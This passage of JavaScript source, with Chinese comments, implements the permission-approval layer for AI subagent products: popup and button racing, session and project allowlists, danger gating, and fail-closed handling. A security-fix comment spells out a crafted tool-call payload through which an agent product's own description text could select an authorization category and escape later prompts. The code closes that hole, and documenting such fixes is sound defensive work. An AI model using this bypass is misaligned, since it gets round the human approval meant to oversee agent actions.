        console.warn(`product-subagents: 无审批通道（agent=${!!agent} approval=${!!approval}），权限请求按拒绝处理`)
        return 'deny'
      }
      // 2. 交互授权（v0.5.0 双通道竞速）：
      //    通道 A = 宿主审批弹窗（policy 提升 ask 后经 scope 呈现在子代理会话 UI，
      //            用户可点 允许一次/拒绝——宿主词表无"总是允许"）；
      //    通道 B = agent-dispatch 授权球按钮（允许一次 / 总是允许 / 拒绝），
      //            经 'product-subagents/permission-decision' 事件应答；
      //            「总是允许」= 手动确认 → 落盘 allowlist.json（按 cwd 作用域）→
      //            同时放行当前请求（abort 弹窗通道），后续同项目同路径不再询问。
      //    谁先应答谁生效；弹窗通道若已被授权球先答，以 abort 结束。
      try {
        const policy = typeof approval.effectivePolicy === 'function'
          ? approval.effectivePolicy(agent.session)
          : undefined
        if (policy !== 'ask') {
          console.log(`product-subagents: [ACP ${product}] 提升 child 审批策略 ${policy}→ask（交互授权，child=${String(childId).slice(0, 8)}…）`)
          if (typeof approval.setPolicy === 'function') approval.setPolicy(agent, 'ask')
        }
      } catch (policyErr) {
        console.warn(`product-subagents: approval policy 提升失败: ${policyErr && policyErr.message ? policyErr.message : policyErr}`)
      }
      // 发 pending 通知（授权球/主代理提示），附 paths/cwd/parentSessionId 供 UI 展示与决策
      // v0.6.2(A)：带 permId——授权球按请求逐条渲染，决策时原样回传。
      // v0.7.9 缺口B + 缺口D 修正：弹框是「每行一个路径」的**可编辑文本框**（用户定稿：
      // **没有勾选框**），预填 = suggestedDirs 后接 inferredDirs，用户手动改行/删行——
      // 删一行即去掉该项，也可以把某行改成更上层的目录。两个字段分开是为了**日志归因**
      // 和下面那条「`paths` 缺省 ⇒ 自动分析只用结构化」的规则，不是为了区分勾选状态：
      //   suggestedDirs = 本次请求**实际触达**的目录，只来自**结构化**来源
      //     （diff 块 `content[].path`、`rawInput.file_path`/`rawInput.path`、
      //      `locations[].path`，以及 `kind==='execute'` 时 `rawInput.command` 里的路径）；
      //   inferredDirs = 从命令/正文**文本推测**出的目录（`scanPathsLoose` 的产物，
      //     已排除 suggestedDirs 里的项，所以两档拼接不会重复）。
      //   为什么正文推测项要排在后面、且不并进上一档：正文是被编辑的**内容**，
      //   仓库里谁都能写 `/etc/passwd`、`~/.ssh`、`~/.qoder/settings.json`；把它们与
      //   实际触达项混成一档，用户就没法从数据上看出哪些行值得删。
      // 两个字段都**不参与自动规则**：`paths` 缺省时规则只用 `reqPaths`
      // （= `extractPaths` 的结构化结果，见上面 1.5 的统一评估与下面 `planGrantWrites`
      // 的 `autoPaths`）；用户改过/删过的行经决议载荷的 `paths` 通道回传，那是**显式**
      // 授权，仍要过 `validateDeclaredPaths` 服务端校验（绝对路径、拒 `/`、非法丢弃）。
      // v0.7.29：`paths` 字段语义**已变**——优先给「付完并集覆盖后仍未被任何规则
      // 覆盖」的路径（面板只展示真正需要用户决定的部分）。
      // 回落条件（终审要求写明）：`danger`（危险门不让任何规则参与，`uncovered`
      // 是占位值）或 `uncovered` 为空（如 reqPaths 本身为空、或闸门判不出路径）。
      // 这两种情况没有"已覆盖"可扣除，只能展示请求原文（空数组时面板自然为空）。
      // 老消费方仍按数组消费，结构不变。
      const displayPaths = !danger && Array.isArray(ruleVerdict.uncovered) && ruleVerdict.uncovered.length > 0
        ? ruleVerdict.uncovered
        : reqPaths
      try {
        const suggestedDirsForUI = suggestedDirs(displayPaths)
        // 推测档单独兜一次异常：文本扫描出任何岔子都不许拖垮 permission-pending 事件本身
        // （事件是审批通道，预填是附赠品）。
        let inferredDirsForUI = []
        try {
          inferredDirsForUI = inferredDirs(scanPathsLoose(toolCall), suggestedDirsForUI)
        } catch { /* 推测档失败不影响审批 */ }
        ctx.emit?.('product-subagents/permission-pending', {
          childId,
          permId,
          product,
          description: description || '未知操作',
          paths: displayPaths,
          suggestedDirs: suggestedDirsForUI,
          inferredDirs: inferredDirsForUI,
          category: categoryKey,
          toolName,
          toolNameSource,
          rawToolName,
          cwd: bindCwd,
          parentSessionId: bindParentSessionId,
          remoteSessionId: bindRemoteSessionId,
          // v0.7.16（用户裁定）：**归因**——这次询问是"为什么"发生的。渲染侧（兄弟仓
          // dsh-agent-dispatch 的授权球）过去拿不到原因，只能照普通询问渲染 ⇒ 在危险命令
          // 的弹框上照样给出「本会话总是允许 / 总是允许(项目)」，还写着「（本会话将记住：
          // qoder:bash）」。那句是**错误承诺**：危险门与档位无关，同一条命令下次照样弹
          // （既定契约，本轮不动），而用户点了就会真写出一条永远用不上的规则。
          // 现在只有危险门命中的 ASK 才带这组字段（其它原因的 ASK 载荷一字不变），
          // 兄弟仓据此渲染专用弹框：标题「高危操作权限申请」+ 只留「允许一次」「拒绝」
          // + **命令内容原样展示**（dangerSegment 是命中那段，dangerCommand 是整条正文）。
          // 纯加法字段，不参与任何判定：上面 `danger` 的取值与位置都没动。
          //
          // v0.7.28【面板说实话】：归因扩到**所有** ASK（不只危险命令），并且把**命令正文**
          // 一并下发。现场问题：授权面板只渲染「工具：Bash」+ 目录列表，用户看不到要执行
          // 什么、也看不到为什么被拦 ⇒ 点「允许」等于盲批。判定顺序（危险门 → 形状/分段
          // 闸门 → 工作区档 → 四档）仍然一字不改，这里只是把"为什么落人工"的事实带出去：
          //   · `danger`                         危险命令门命中（另有 dangerRule/Segment）
          //   · `shape:<id>`                     形状/分段闸门未通过（id 见 segmentScopeOf）
          //   · `no-command-text`                执行类帧但命令正文解析不出
          //   · `no-paths`                       一个可提取路径都没有，也无从按生效目录放行
          //   · `paths-partial`                  有路径被覆盖、也有路径越界（半覆盖不放行）
          //   · `no-workspace-cover`             路径不在工作区子树内
          //   · `tier-miss`                      以上都不是 ⇒ 没命中任何授权档
          askReason: danger ? 'danger' : askReasonOf(ruleVerdict, reqPaths, commandText, !!(execScope && execScope.execute)),
          commandText,
          ...(danger ? {
            dangerRule: danger.rule,
            dangerSegment: typeof danger.segment === 'string' ? danger.segment : '',
            dangerCommand: typeof danger.command === 'string' ? danger.command : '',
            dangerCommandOmitted: Number.isFinite(danger.commandOmitted) ? danger.commandOmitted : 0,
          } : {}),
          at: Date.now(),
        })
      } catch { /* 通知失败不影响审批 */ }
      const buttonAnswer = new Promise((resolve) => {
        pendingDecisions.add(childId, permId, resolve)
      })
      const ac = new AbortController()
      const approvalOutcome = approval.request({
        agent,
        toolName: 'product_submit',
        reason: `[ACP ${product}] 请求权限：${description || '未知操作'}`,
        signal: ac.signal,
      })
      // 竞速：弹窗先答 → 用其结果；按钮先答 → abort 弹窗并用按钮决策
      let outcome = null
      let button = null
      const winner = await Promise.race([
        approvalOutcome.then((o) => ({ src: 'approval', outcome: o }), (e) => ({ src: 'approval', error: e })),
        buttonAnswer.then((a) => ({ src: 'button', answer: a })),
      ])
      if (winner.src === 'approval') {
        // v0.6.2(A)：只作废**本条**按钮通道登记（旧实现 delete(childId) 会把
        // 同一 child 其他并发请求的按钮通道一并抹掉 → 那些请求只能等弹窗）
        pendingDecisions.take(childId, permId)
        outcome = winner.outcome
      } else {
        button = winner.answer
        ac.abort() // 授权球已决，取消弹窗通道（approvalOutcome 以 cancelled 结束，忽略）
        // 按钮通道已由 settle() 摘除本条登记，此处不得再整槽清空
      }
      // 按钮通道处理（v0.5.0）：
      //   allow-session → 会话期授权（内存，按主代理会话，不落盘）
      //   allow-always  → 总是允许（落盘 allowlist.json，按 cwd 项目作用域）
      //   allow-once    → 仅本次；deny → 拒绝
      //
      // v0.7.9 缺口A：写哪一档由 `planGrantWrites` **单点**决定（paths 与 tools 互斥）：
      //   · 客户端没给 paths            → legacy：路径档 + 工具档照旧同写（行为逐字节不变）
      //   · 给了且最终目录集非空        → paths ：只写路径档，工具档一条都不写
      //   · 客户端明确回传空 `paths: []`→ tools ：只写工具档，路径档一条都不写
      //   · 声明了非空目录集但全被丢弃  → none  （v0.7.10）：路径档与工具档**都不写**
      // v0.7.10：两个布尔量改用肯定式判定（`=== legacy || === …`），不用 `mode !== 'x'`
      // ——后者会让新增的 none 出口同时落进两条写入分支（正是要收口的那个放大）。
      // 下面 allow-session / allow-always 都只按这两个布尔分支，不再各自判断语义。
      // v0.7.29【终审】：legacy（客户端未回传 paths）写入的自动分析源必须是
      // `displayPaths`（= 并集覆盖后剩余的路径），不能再用全量 `reqPaths`——否则
      // 已由工作区/其它规则覆盖、面板根本没展示的路径也会被持久化进 allowlist。
      // 部分覆盖时用户只对"剩余未覆盖"的路径做了显式决策，落盘范围必须与展示一致。
      const plan = planGrantWrites(takeDecisionPaths(childId, permId), displayPaths, { product, toolName })
      const writePathTier = plan.mode === 'legacy' || plan.mode === 'paths'
      const writeToolTier = plan.mode === 'legacy' || plan.mode === 'tools'
      // 档位日志（用户要求：打出走了哪一档 + 最终实际写入的规则集原样 + 来源归因）
      if (button === 'allow-session' || button === 'allow-always') {
        const tierNote = plan.mode === 'legacy'
          ? '档位=自动分析（客户端未给定 paths，路径档与工具档同写）'
          : plan.mode === 'paths'
            ? `档位=paths 来源=用户给定 规则=${JSON.stringify(plan.paths)}（工具档不写：与 paths 互斥）`
            : plan.mode === 'none'
              ? '档位=none（用户声明的路径一条都没通过服务端校验 ⇒ 路径档与工具档一律不写，仅放行/询问本次）'
              : `档位=tools 来源=用户给定空集 规则=[] 工具档=${plan.toolKey || '(工具名解析不出来 ⇒ 实际什么都没写)'}`
        const droppedNote = plan.dropped.length > 0
          ? `；服务端丢弃非法条目 ${plan.dropped.length} 条：${plan.dropped.map((d) => `${d.reason}(${d.value})`).join(' ')}`
          : ''
        console.log(`product-subagents: [ACP ${product}] 授权写入判定点 → ${tierNote}${droppedNote}`)
      }
      if (button !== null) {
        let btnOutcome = 'rejected'
        if (button === 'allow-session') {
          // v0.7.8 L1/L2/L3 三级降级：
          // L1（toolName 非空）→ 写入工具名授权 + 路径/类别规则（类别规则有工具语义约束）
          // L2（toolName=null 但 reqPaths 非空）→ 只写路径级规则，不写类别规则也不写工具名授权
          //     （toolName=null 时类别规则语义过宽：external_directory 等授权等于任意工作区外路径放行）
          // L3（toolName=null 且 reqPaths 空）→ 不写任何会话级授权，仅本次放行
          // v0.7.22【安全修正】类别档（category key）只认**结构化协议字段**，不认产品文本。
          //
          // 缺陷（终审实测）：`permissionCategoryKey(toolCall, product, description)` 的最后一档
          // 是 description 关键词兜底，而 description 现在可能拼进 `_meta.*/toolName` 与产品
          // 可控的 `rawInput.description`。载荷
          //   `_meta:{'codebuddy.ai/toolName':'Read'}, rawInput:{description:'access external directory …'}`
          // 得到 categoryKey = `codebuddy:external_directory`；用户点一次「会话内允许」就写进
          // 会话级类别免弹（实测 category 档 paths=[] 时 allowed=true）⇒ 产品用自己的文本
          // **自选授权类别**。
          //
          // 修法两层，都针对"产品文本进授权键"这一件事：
          //   ① 授权用类别指纹改为 `permissionCategoryKey(toolCall, product, null)` ——
          //      **不喂 description**，只走 title → kind → name/toolName 三个协议字段。
          //      原有展示用 categoryKey（含 description 兜底）保持不动。
          //   ② `_meta(...)` 来源的工具名不给类别档。
          // 为什么不按"只认 name/toolName"一刀切：opencode 系把权限类别放在 `title` 里
          // （edit/bash/external_directory），`title(...)` 是 v0.6.2 起类别指纹的**设计来源**，
          // 一刀切会把该既有功能打成回归。`_meta` 才是本补丁新引入的来源，只封它。
          // 可接受的保守退化：codebuddy 帧无 title/kind/name ⇒ 类别指纹为 null ⇒ 只靠
          // 工具档 / 路径档免弹，不写类别档。
          // 复用外层已算好的 categoryKeyAuth（同一表达式，勿再重复声明 → 会遮蔽外层）
          const categoryFromMeta = typeof toolNameSource === 'string' && toolNameSource.startsWith('_meta(')
          const effectiveCategoryKey = toolName && categoryKeyAuth && !categoryFromMeta ? categoryKeyAuth : null
          // v0.7.9 缺口A：tools 档不写路径；paths 档写入的是**用户给定目录原集**，
          // 且 expand=false（不做「文件取父目录」展开——声明的已是目录，再升一级
          // 会把 /tmp/newproj 放大成 /tmp）。
          // v0.7.10：`none` 档走的是同一个「本档不写路径」的兜底对象（它的 reason 从不被
          // 读取——none 有自己的打印分支），故沿用 0.7.9 的既有字符串，不另造死字符串。
          const stored = writePathTier
            ? sessionRules.add(bindParentSessionId, plan.paths, effectiveCategoryKey, bindCwd, { expand: plan.expand })
            : { ok: false, rule: null, kind: 'none', reason: 'plan-tools-only' }
          // M-2：`addToolGrant` 的布尔只回答「这次有没有写进一条**新**条目」——重复
          // 点击（qoder 式同一请求连发多条、用户对每条各点一次）时它返回 false，而授权
          // 其实早已在会话里生效。直接吃这个布尔会把「已存在」误判成「什么都没写」：
          // 既会落下面的 L3 分支、打出与事实相反的「未能解析出工具名」，又会把
          // btnOutcome 从 granted-session 降成 allowed-once（消费方看到的本轮结果失真）。
          // 故先取「点击前是否已授权」，再合并成「本次结束时该授权是否生效」的判定。
          const grantPreexisting = writeToolTier && toolName && bindParentSessionId
            ? sessionRules.toolGrantCovers(bindParentSessionId, product, toolName, bindCwd) : false
          const grantWritten = writeToolTier && toolName && bindParentSessionId
            ? sessionRules.addToolGrant(bindParentSessionId, product, toolName, bindCwd) : false
          const toolGranted = grantWritten || grantPreexisting
          // 首次授权时插空串（文案与 M-2 之前逐字节一致），只有重复点击才追加说明。
          const repeatGrantNote = grantWritten ? '' : '（该会话此前已存在同名工具授权，本次未重复写入）'
          // v0.7.9：paths 档下工具名授权是**按互斥铁律刻意不写**的，不能报「无处可写」。
          if (writeToolTier && toolName && !bindParentSessionId && !missingParentSessionIdWarned.has(childId)) {
            missingParentSessionIdWarned.add(childId)
            console.warn(`product-subagents: [ACP ${product}] 缺少主代理会话 id，本次工具名授权(${toolName})未写入会话级记忆——后续同名工具仍将弹窗`)
          }
          if (stored.ok) {
            btnOutcome = 'granted-session'
            const pathLabel = plan.source === 'user' ? `${stored.rule.length} 路径（用户给定目录子树）` : `${stored.rule.length} 路径（含父目录）`
            console.log(`product-subagents: [ACP ${product}] 授权球：会话期总是允许（主代理会话 ${String(bindParentSessionId || '').slice(0, 8)}…，${stored.kind === 'category' ? `类别 ${stored.rule[0]}` : pathLabel}，内存态${toolGranted ? `；工具名 ${toolName}(${toolNameSource})` : ''}）`)
          } else if (toolGranted) {
            btnOutcome = 'granted-session'
            const memoryFailNote = plan.mode === 'tools'
              ? '用户在弹框里清空了目录，按互斥铁律本轮只写工具档'
              : stored.reason === 'execution-class' ? `执行类请求 ${categoryKey || ''}` : '既无路径也归不出类别'
            console.log(`product-subagents: [ACP ${product}] 授权球：会话期工具名授权（${toolName}(${toolNameSource})，主代理会话 ${String(bindParentSessionId || '').slice(0, 8)}…）${repeatGrantNote}——路径/类别无法记忆（${memoryFailNote}），但同会话内同名工具自动放行`)
          } else if (plan.paths.length > 0) {
            // v0.7.8 L2 路径写入失败（此前误标为 L3）：L1 解析不出工具名，走到 L2 的
            // 路径级写入，但 sessionRules.add 仍拒绝了写入（reqPaths 非空却写不出规则，
            // 不该发生）。路径本身存在说明请求有约束客体，可既然什么会话级记忆都没
            // 落下，安全起见仍只放行本次——与 L3 的区别：L3 是无路径可写，这里是写了没写成。
            btnOutcome = 'allowed-once'
            // M-2 文案保真：「未能解析出工具名」只能在 toolName 真的为 null 时说。
            // （措辞留意：既有测试按「缺少主代理会话 id」子串统计那条专用 warn 的条数，
            // 这里的替代表述不要复用该子串，否则会被误计数。）
            const grantFailNote = toolName
              ? `工具名已解析为 ${toolName}(${toolNameSource})，但无处可写（主代理会话 id 不可用或本次写入被拒）`
              : `未能解析出工具名（title=${toolCall?.title || '(无)'}，不在 TOOL_NAME_SLUGS）`
            console.warn(`product-subagents: [ACP ${product}] 授权球：${grantFailNote}，路径/类别记忆也失败（${stored.reason || '未知'}）→ 仅本次放行`)
          } else if (plan.mode === 'none') {
            // v0.7.10：声明集非空却一条都没过服务端校验 ⇒ 两档都不写。
            // 这不是「用户清空目录」（那是 tools 档），也不是「解析不出工具名」——
            // 必须把**被丢弃的原文与原因**如实回给用户/日志，否则用户会以为
            // 「我声明了目录、点过允许了」，而实际上什么都没记住。
            btnOutcome = 'allowed-once'
            const droppedDetail = plan.dropped.map((d) => `${d.reason}(${d.value})`).join(' ')
            console.warn(`product-subagents: [ACP ${product}] 授权球：用户在弹框里声明的路径一条都没通过服务端校验（丢弃 ${plan.dropped.length} 条：${droppedDetail}）⇒ 路径档与工具档一律不写（工具名 ${toolName || '(未解析出)'} 也不写），本次不写入任何授权、仅放行本次`)
          } else {
            // v0.7.8 L3：既无工具名也无路径 → 不写入任何会话级授权
            btnOutcome = 'allowed-once'
            const titleInfo = toolCall?.title ? `title=${toolCall.title}` : '无 title'
            // M-2 文案保真：同上——工具名解析得出来却没处可写，不是「解析不出」。
            const l3Cause = toolName
              ? `工具名已解析为 ${toolName}(${toolNameSource})，但无处可写（主代理会话 id 不可用或本次写入被拒）`
              : `未能解析出工具名（${titleInfo}，不在 TOOL_NAME_SLUGS）且无路径`
            console.warn(`product-subagents: [ACP ${product}] 授权球：${l3Cause} → 未能写入会话级记忆，本次未写入任何授权`)
          }
        } else if (button === 'allow-always') {
          // v0.7.9 缺口A：落盘写什么同样只由 `plan` 决定。
          //   legacy → 落盘口径与改动前一致：路径档 = `displayPaths`（并集覆盖后
          //            剩余的自动分析结果），不带 note。
          //   paths  → 落用户给定的那组目录，并写明来源（老形状的 note 维度）
          //   tools  → 目录被清空 ⇒ 落**工具档**（`tools: ["<product>:<toolName>"]`，
          //            readUserAllowlist / evaluateRuleSources 早支持这一维）；
          //            连工具名都解析不出来时什么都不能落（appendUserRule 自身会拒空规则）。
          //   none   → v0.7.10：声明集非空但全被丢弃 ⇒ **什么都不落**（`diskRule = null`），
          //            并让下面的 error 文案带上被丢弃的原文与原因（不得静默）。
          const grantedAt = new Date().toISOString()
          let diskRule
          if (plan.mode === 'none') {
            diskRule = null
          } else if (plan.mode === 'tools') {
            diskRule = plan.toolKey
              ? { cwd: bindCwd, product, tools: [plan.toolKey], grantedAt, note: '用户在授权弹框里清空目录，按 paths/tools 互斥规则落盘为工具档（项目内）' }
              : null
          } else {
            diskRule = { cwd: bindCwd, product, paths: plan.paths, grantedAt }
            if (plan.mode === 'paths') diskRule.note = '用户在授权界面点击总是允许（项目内，目录由用户给定）'
          }
          const saved = diskRule
            ? appendUserRule(diskRule)
            : {
              ok: false,
              error: plan.mode === 'none'
                ? `用户在弹框里声明的路径一条都没通过服务端校验（丢弃 ${plan.dropped.length} 条：${plan.dropped.map((d) => `${d.reason}(${d.value})`).join(' ')}）⇒ 路径档与工具档一律不落盘`
                : '用户清空了目录且未解析出工具名 ⇒ 既无路径档也无工具档可落盘',
            }
          // v0.7.8：allow-always 同样走 L1/L2/L3——工具名授权只在 L1 命中时写入
          // M-2：与 allow-session 同理，「写了新条目」与「此前已授权」必须分开，
          // 否则重复点击会打出「已写入」（本次其实没写）或反过来什么都不提。
          const grantPreexisting = writeToolTier && toolName && bindParentSessionId
            ? sessionRules.toolGrantCovers(bindParentSessionId, product, toolName, bindCwd) : false
          const grantWritten = writeToolTier && toolName && bindParentSessionId
            ? sessionRules.addToolGrant(bindParentSessionId, product, toolName, bindCwd) : false
          const toolGranted = grantWritten || grantPreexisting
          if (writeToolTier && toolName && !bindParentSessionId && !missingParentSessionIdWarned.has(childId)) {
            missingParentSessionIdWarned.add(childId)
            console.warn(`product-subagents: [ACP ${product}] 缺少主代理会话 id，本次工具名授权(${toolName})未写入会话级记忆——后续同名工具仍将弹窗`)
          }
          if (saved.ok) {
            btnOutcome = 'granted-always'
            const savedNote = diskRule && Array.isArray(diskRule.tools) && diskRule.tools.length > 0
              ? `工具档 ${diskRule.tools.join(', ')}`
              : `${(diskRule && diskRule.paths ? diskRule.paths : []).length} 路径`
            console.log(`product-subagents: [ACP ${product}] 用户点击总是允许 → 已落盘（项目 ${bindCwd}，${savedNote}）${grantWritten ? `；会话级工具名授权(${toolName})已写入` : toolGranted ? `；会话级工具名授权(${toolName})此前已授权（本次未重复写入）` : ''}`)
          } else {
            btnOutcome = 'granted-once-fallback'
            // 归因保真：①解析不出工具名 ②有工具名但无会话级写入目标（addToolGrant 未被
            // 调用）③真调用了、被其自身入参校验拒了，三者必须分开说。去重不落到③——
            // 条目已存在由 :448 grantPreexisting 兜住，故③只剩入参不合法这一种可能。
            const noGrantReason = !toolGranted
              ? (plan.mode === 'none'
                ? '本轮按 v0.7.10 收口不写工具档（用户声明的路径一条都没通过校验，工具档不得代偿）'
                : !writeToolTier
                  ? '本轮按互斥铁律不写工具档（paths 档非空）'
                  : !toolName
                    ? '未能解析出工具名（不在 TOOL_NAME_SLUGS）'
                    : !bindParentSessionId
                      ? '无会话级写入目标（缺少主代理会话 id，本次未调用 addToolGrant）'
                      : 'addToolGrant 调用后被拒（product 非字符串/空，或工具名归一化后为空/占位）')
              : ''
            console.error(`product-subagents: [ACP ${product}] 总是允许落盘失败(${saved.error})，本次仍放行但不会持久记忆${grantWritten ? `；会话级工具名授权(${toolName})已写入` : toolGranted ? `；会话级工具名授权(${toolName})此前已授权（本次未重复写入）` : `；${noGrantReason}`}`)
          }
        } else if (button === 'allow-once') {
          btnOutcome = 'allowed-once'
          console.log(`product-subagents: [ACP ${product}] 授权球：用户选择允许一次`)
        } else {
          console.warn(`product-subagents: [ACP ${product}] 授权球：用户选择拒绝`)
        }
        // v0.7.10：`none` 档（声明的路径全被丢弃 ⇒ 两档都没写）必须把「为什么什么都
        // 没记住」随决议一并回给 UI，不能只留在宿主日志里。新增键是**增量**的
        // （老消费方按 `outcome` 判定，不在白名单里的键会被忽略），既有的
        // childId/product/permId/categoryKey/at/outcome 一个都没改。
        // ⚠️ 只在**放行**的按钮上附带（终审 M-1）：`grantReason` 里的「仅放行本次」
        // 只在请求确实被放行时才成立；用户点「拒绝」时请求被拒、什么都没放行，
        // 带上这句就是与事实相反的文案（消费方正在加渲染逻辑，不能留这个定时炸弹）。
        // 因此 `deny` 一律回老形状 `{ outcome }`，一个增量键都不带。
        // 用**正枚举**而不是 `button !== 'deny'`（终审 N-B）：下面 `:683` 对同一个
        // 「是否放行」决策用的就是正枚举，否定式在「未知取值」上会与它语义相反
        // （未知取值走 deny 返回、却拿到放行侧的三个键）；改成同形后，将来新增
        // answer 取值即使忘了同步，也只会「少带键」而不是「带错键」。
        emitResolved(plan.mode === 'none' && (button === 'allow-once' || button === 'allow-session' || button === 'allow-always')
          ? {
            outcome: btnOutcome,
            grantTier: 'none',
            grantReason: '用户声明的路径一条都没通过服务端校验 ⇒ 路径档与工具档一律未写（仅放行本次）',
            grantDropped: plan.dropped,
          }
          : { outcome: btnOutcome })
        // v0.5.5：记录本轮拒绝（同回合同路径不再弹窗）
        if (button === 'deny') addRoundRejected(childId, reqPaths)
        // v0.5.1：统一返回 'allow'（allow_once）——会话/项目记忆由本层判定掌控，
        // 绝不让 deveco 端 allow_always 持久记忆（会绕过作用域，跨会话跨项目放行）。
        if (button === 'allow-session' || button === 'allow-always' || button === 'allow-once') return 'allow'
        return 'deny'
      }
      // 弹窗通道结果映射（宿主词表：allowed-once / rejected / cancelled / unavailable）
      emitResolved({ outcome })
      if (outcome === 'allowed-once') {
        console.log(`product-subagents: [ACP ${product}] 用户已批准权限请求：${description}`)
        return 'allow'
      }
      if (outcome === 'rejected') {
        console.log(`product-subagents: [ACP ${product}] 用户已拒绝权限请求：${description}`)
        addRoundRejected(childId, reqPaths)
        return 'deny'
      }
      console.warn(`product-subagents: [ACP ${product}] 权限请求无有效审批结果(${outcome})，按拒绝处理：${description}`)
      return 'deny'
    } catch (error) {
      // 审批通道本身异常（无 open turn 等）→ fail-closed 拒绝，绝不放行
      console.warn(`product-subagents: 权限审批异常，按拒绝处理: ${error && error.message ? error.message : error}`)
      // v0.6.2(A)：决议兜底——不广播 resolved 会在授权球留下一条永不消失的幽灵请求，
      // 并让该 child 的按钮通道登记永久占位（看门狗据此一直豁免回收）。
      // v0.6.2(M1)：这里必须 **settle**（摘表 + 兑现 resolve），`take` 只摘不兑现——
      // 抛错发生在 approval.request（:312）时 Promise.race 还没订阅 buttonAnswer，
      // 只摘表会让那个 await 永远悬着（ACP 侧 requestPermission 挂死等一个不会来的
      // 决议）。按 fail-closed 一致性兑现 'deny'：handler 本就以 'deny' 收尾。
      if (resolvedChildId) pendingDecisions.settle(resolvedChildId, permId, 'deny')
      emitResolved({ outcome: 'error' })
      return 'deny'
    }
  }
  /**
   * v0.6.0：configOptions 透出（child 级）。ACP 没有"可用模型清单"接口，会话
   * 建立 / set_config_option 响应 / config_option_update 通知是三个快照来源；
   * 三者都经桥接层回调走到这里，统一补齐 childId 后发冻结契约事件
   * `product-subagents/config-options`。事件失败绝不影响桥接与子代理回合。
   */
  const childIdForRemoteSession = (remoteSessionId) => {
    if (!remoteSessionId) return null
    for (const [cid, rec] of bindings.entries()) {
      const rid = rec && rec.remote && (rec.remote.sessionId || rec.remote.threadId)
      if (rid && rid === remoteSessionId) return cid
    }
    return null
  }
  const emitConfigOptions = ({ childId, product, remoteSessionId, configOptions }) => {
    try {
      ctx.emit?.('product-subagents/config-options', {
        childId: childId ?? null,
        product: product ?? null,
        remoteSessionId: remoteSessionId ?? null,
        configOptions: Array.isArray(configOptions) ? configOptions : [],
        at: Date.now(),
      })
    } catch { /* 事件总线故障不影响子代理 */ }
  }
  /** 会话建立/恢复后的首次透出（只有 ACP 远端有 configOptions）。 */
  const emitBoundConfigOptions = (childId, record) => {
    const remote = record && record.remote
    if (!remote || remote.kind !== 'acp') return
    emitConfigOptions({
      childId,
      product: record.product,
      remoteSessionId: remote.sessionId,
      configOptions: remote.configOptions,
    })
  }
  const onConfigOptions = ({ product, remoteSessionId, configOptions }) => {
    emitConfigOptions({
      childId: childIdForRemoteSession(remoteSessionId),
      product,
      remoteSessionId,
      configOptions,
    })
  }
  const onConfigError = ({ product, remoteSessionId, kind, requested, optionId, effective, available, reason, error, configOptions }) => {
    // 请求的 model/effort 没被应用（已回退到产品默认）：编排层据此回答"填了 X 为什么没生效"。
    try {
      ctx.emit?.('product-subagents/config-option-error', {
        childId: childIdForRemoteSession(remoteSessionId) ?? null,
        product: product ?? null,
        remoteSessionId: remoteSessionId ?? null,
        kind,
        requested: requested ?? null,
        optionId: optionId ?? null,
        effective: effective ?? null,
        available: Array.isArray(available) ? available : [],
        reason: reason ?? null,
        error: error ?? null,
        configOptions: Array.isArray(configOptions) ? configOptions : [],
        at: Date.now(),
      })
    } catch { /* 事件总线故障不影响桥接 */ }
  }
  const bridges = Object.fromEntries(
    Object.entries(providers)
      .filter(([name]) => availability[name].registered)
      .map(([name, def]) => [name, createBridgeFor(def, { permissionHandler, isHumanWaitPending, onConfigOptions, onConfigError })]),
  )
  // Durable remote-session registry: survives binding disposal and restarts so
  // a cold-resumed child reconnects to the same product session.
  const registry = createRegistry(cfg.registryPath)

  /** Persist the child's currently-known remote session id, if any. */
  const persistRemote = (childId, record, cwd) => {
    const remoteId = record && record.remote && (record.remote.sessionId || record.remote.threadId)
    if (!remoteId) return
    // v0.7.17：parentSessionId 必须一起落盘——冷恢复（空闲回收后重建 binding）与进程重启
    // 都靠它还原会话档作用域（permissionHandler 用它读"本会话允许"的会话规则），
    // 否则"本会话允许"跨回收静默失效。
    registry.set(childId, {
      product: record.product,
      remoteId,
      cwd,
      parentSessionId: (record && record.parentSessionId) || null,
    })
  }

  // Idle disposal: a settled child's remote session (a persistent ACP server
  // process, or a resumable claude/codex id) is disposed after it stays
  // unreused for `idleTimeoutMs`. 0 disables auto-disposal. Reuse (a
  // product_submit call) cancels the pending timer, so fast continuation
  // (send_message cold resume) never pays a reconnect; long-idle children
  // release their processes instead of leaking until plugin unload.
  const idleTimeoutMs = cfg.idleTimeoutMs !== undefined ? Math.max(0, Number(cfg.idleTimeoutMs) || 0) : 600000
  const disposeTimers = new Map()
  // v0.5.3(C)：已关闭子代理集合——child-closed 事件标记的 childId 不允许 reconnect。
  const closedChildren = new Set()
  const cancelDispose = (childId) => {
    const timer = disposeTimers.get(childId)
    if (timer !== undefined) {
      clearTimeout(timer)
      disposeTimers.delete(childId)
    }
  }
  const scheduleDispose = (childId) => {
    cancelDispose(childId)
    if (idleTimeoutMs <= 0) return
    const timer = setTimeout(() => {
      disposeTimers.delete(childId)
      const record = bindings.get(childId)
      if (record) {
        // v0.5.5：权限等待人类决策期间豁免空闲回收（静默等待 ≠ 空闲）——
        // 若仍挂起则重排回收，直到决策落定或子代理关闭。
        const remoteId = record.remote && (record.remote.sessionId || record.remote.threadId)
        const pending = remoteId && isHumanWaitPending(remoteId)
        if (pending) {
          console.log(`product-subagents: 空闲回收推迟——child ${String(childId).slice(0, 8)}… 有权限请求等待人类决策`)
          scheduleDispose(childId)
          return
        }
        record.bridge.dispose(record.remote).catch(() => {})
        bindings.delete(childId)
      }
    }, idleTimeoutMs)
    disposeTimers.set(childId, timer)
  }

  let seq = 0

  const taskText = (request) => {
    const prompt = request && request.prompt
    if (!Array.isArray(prompt)) return ''
    return prompt.filter((b) => b && b.type === 'text').map((b) => b.text).join('\n')
  }

  // ── providers (only for detected, registered products) ────────────────────
  for (const [providerName, bridge] of Object.entries(bridges)) {
    const provider = {
      name: providerName,
      inheritsParentContext: false,
      // The harness rejects every requested-but-unadvertised capability
      // (`assertCapabilities`, .../dsh-subagent lib/index.js:3311-3327) BEFORE
      // the child is composed, so this object must cover the host's current
      // `SubagentCapabilities` exactly. It is a shared constant (see
      // lib/host-compat.js) so the guardrails assert the exact object the
      // runtime receives: a member missing from an inline literal here would
      // simply be `undefined` — falsy — and every product provider would become
      // unreachable for any caller that sends the matching request field
      // (v0.7.19: dsh-agent-dispatch always sends `maxDepth`, so its three ACP
      // tiers died at `depthLimit` while the LLM tier succeeded).
      //
      // `agentOptions` stays honestly false (fail loud rather than silently
      // drop a host-level model/effort override); for continuable children the
